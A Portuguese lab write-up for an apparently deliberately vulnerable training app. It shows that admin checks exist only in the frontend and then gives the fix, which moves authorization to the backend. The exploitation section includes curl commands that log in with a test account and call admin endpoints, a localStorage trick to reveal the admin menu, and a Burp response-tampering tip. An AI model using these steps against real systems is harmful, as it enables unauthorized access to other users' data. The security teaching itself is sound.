# 3 — Validação de admin só no front

**Branches:** `3-admin-no-front` · `3-admin-no-front-correcao`

## Problema
A tela de admin é escondida no front por um `if (user.role === 'admin')`. Mas o
**backend não valida** se quem chama `/api/admin/*` é admin — só exige estar logado.
Resultado: qualquer usuário comum acessa os dados de todos. Como o front decide tudo no
cliente, dá até para forçar o menu via `localStorage`.

## Como explorar
```bash
git checkout 3-admin-no-front
npm run dev
```
**1) Direto na API** (Burp/curl) — logue como `ana@cliente.dev` e pegue o token:
```bash
TOKEN=$(curl -s localhost:3001/api/auth/login -H 'content-type: application/json' \
  -H 'X-Requested-With: VibeCRM' -c /tmp/j \
  -d '{"email":"ana@cliente.dev","senha":"Ana@2026!"}' | npx --yes node -e 'process.stdin.on("data",d=>console.log(JSON.parse(d).accessToken))')
curl -s localhost:3001/api/admin/metricas -H "authorization: Bearer $TOKEN"   # 200 com tudo!
```
**2) Pelo front** — no console do navegador:
```js
localStorage.setItem('vibe_is_admin', '1'); location.reload();   // o menu "Painel admin" aparece
```
No **Burp Suite**: intercepte a resposta de `/api/auth/login` e troque `"role":"user"` por
`"role":"admin"` — o front renderiza o painel e o back entrega os dados.

## Correção (`3-admin-no-front-correcao`)
- Autorização no **backend**: `router.use(requireAuth, requireAdmin)`.
- O `role` vem do **banco**, nunca do cliente. Não-admin recebe **403**.
- Esconder no front é só UX; a decisão de acesso é sempre no servidor.
